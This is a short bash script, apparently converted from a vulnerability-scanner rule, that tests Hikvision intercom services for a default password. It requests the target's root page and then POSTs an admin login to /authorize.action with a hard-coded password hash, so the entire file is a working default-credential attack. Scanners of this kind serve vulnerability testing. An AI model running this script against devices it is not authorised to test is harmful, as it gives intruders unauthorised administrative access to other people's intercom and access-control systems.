#!/bin/bash
# Converted from pocs\hikvision-intercom-service-default-password.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe POST "$1/authorize.action" "username=admin&userpsw=827ccb0eea8a706c4c34a16891f84e7b&language=zh_cn
"
